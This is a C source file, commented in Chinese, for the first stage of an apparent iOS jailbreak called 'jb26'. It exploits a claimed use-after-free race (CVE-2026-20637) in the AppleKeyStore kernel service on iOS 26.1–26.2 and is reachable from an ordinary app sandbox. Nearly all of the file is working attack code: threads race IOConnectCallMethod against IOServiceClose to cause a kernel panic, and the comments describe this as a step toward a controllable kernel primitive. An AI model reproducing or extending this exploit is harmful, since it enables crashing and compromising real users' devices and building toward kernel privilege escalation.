// jb26 :: stage1 —— CVE-2026-20637 AppleSEPKeyStore IOCommandGate UAF
//
// 漏洞：AppleKeyStore 的 open/close 与 IOConnectCallMethod 之间存在竞态，
//       IOServiceClose 之后 command gate 仍可能被调用 → element modified after free。
// 可达性：普通 App 沙盒内即可触达（Apple 的 CVE 描述就是 "An app may be able to
//       cause unexpected system termination"），不需要任何私有 entitlement。
// 版本：iOS 26.1 ~ 26.2 有效（实测），26.3 修掉。
// 参考：https://github.com/0xjohnnydev/CVE-2026-20637-AppleSEPKeyStore-UAF
//
// 注意：这一阶段命中就是 panic。这是**预期行为**，也是 stage1 的验收标准：
//       能稳定复现 panic，说明竞态窗口被你打中了，接下来才是把它变成可控原语。
#include "exploit.h"

#include <mach/mach.h>
#include <IOKit/IOKitLib.h>
#include <pthread.h>
#include <stdatomic.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>

static _Atomic(io_connect_t) g_conn = IO_OBJECT_NULL;
static _Atomic(bool) g_stop = false;
static _Atomic(uint64_t) g_calls = 0;
static _Atomic(uint64_t) g_closes = 0;

static void *caller_thread(void *arg)
{
    (void)arg;
    uint64_t scalars[6] = {0};
    while (!atomic_load(&g_stop)) {
        io_connect_t c = atomic_load(&g_conn);
        if (c == IO_OBJECT_NULL) {
            continue;
        }
        for (uint32_t sel = 0; sel < 16; sel++) {
            IOConnectCallMethod(c, sel, scalars, 6, NULL, 0, NULL, NULL, NULL, NULL);
            atomic_fetch_add(&g_calls, 1);
        }
    }
    return NULL;
}

static void *closer_thread(void *arg)
{
    (void)arg;
    while (!atomic_load(&g_stop)) {
        io_connect_t c = atomic_load(&g_conn);
        if (c == IO_OBJECT_NULL) {
            continue;
        }
        IOServiceClose(c);
        atomic_store(&g_conn, IO_OBJECT_NULL);
        atomic_fetch_add(&g_closes, 1);
    }
    return NULL;
}

int aks_open(io_connect_t *out)
{
    io_service_t svc = IOServiceGetMatchingService(MACH_PORT_NULL,
                                                   IOServiceMatching(AKS_SERVICE_NAME));
    if (!svc) {
        jb26_log("AppleKeyStore 服务没找到（沙盒拦了？）");
        return -1;
    }
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0x2022, out);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) {
        jb26_log("IOServiceOpen 失败: 0x%x", kr);
        return -1;
    }
    return 0;
}

void aks_close(io_connect_t conn)
{
    if (conn != IO_OBJECT_NULL) {
        IOServiceClose(conn);
    }
}

int aks_race_run(void)
{
    pthread_t callers[AKS_NUM_CALLERS];
    pthread_t closers[AKS_NUM_CLOSERS];

    g_jb26_state = JB26_RACE_RUNNING;
    atomic_store(&g_stop, false);

    for (int i = 0; i < AKS_NUM_CALLERS; i++) {
        pthread_create(&callers[i], NULL, caller_thread, NULL);
    }
    for (int i = 0; i < AKS_NUM_CLOSERS; i++) {
        pthread_create(&closers[i], NULL, closer_thread, NULL);
    }

    // 主线程：疯狂开关连接，不给 close/call 竞态留任何空隙
    for (int i = 0; i < AKS_ITERATIONS; i++) {
        io_connect_t conn = IO_OBJECT_NULL;
        uint32_t type = (i % 4 == 0) ? 0x2022 : (i % 4 == 1) ? 0xbeef : (i % 4 == 2) ? 0x1337 : 0x4141;
        io_service_t svc = IOServiceGetMatchingService(MACH_PORT_NULL,
                                                       IOServiceMatching(AKS_SERVICE_NAME));
        if (!svc) {
            break;
        }
        IOServiceOpen(svc, mach_task_self(), type, &conn);
        IOObjectRelease(svc);
        atomic_store(&g_conn, conn);
        if ((i & 0x3FF) == 0) {
            jb26_log("iter=%d calls=%llu closes=%llu", i,
                     (unsigned long long)atomic_load(&g_calls),
                     (unsigned long long)atomic_load(&g_closes));
        }
    }

    atomic_store(&g_stop, true);
    for (int i = 0; i < AKS_NUM_CALLERS; i++) {
        pthread_join(callers[i], NULL);
    }
    for (int i = 0; i < AKS_NUM_CLOSERS; i++) {
        pthread_join(closers[i], NULL);
    }

    // 跑到这里说明没命中（窗口没打中，或系统已修）
    jb26_log("竞态结束未命中：calls=%llu closes=%llu",
             (unsigned long long)atomic_load(&g_calls),
             (unsigned long long)atomic_load(&g_closes));
    return 0;
}
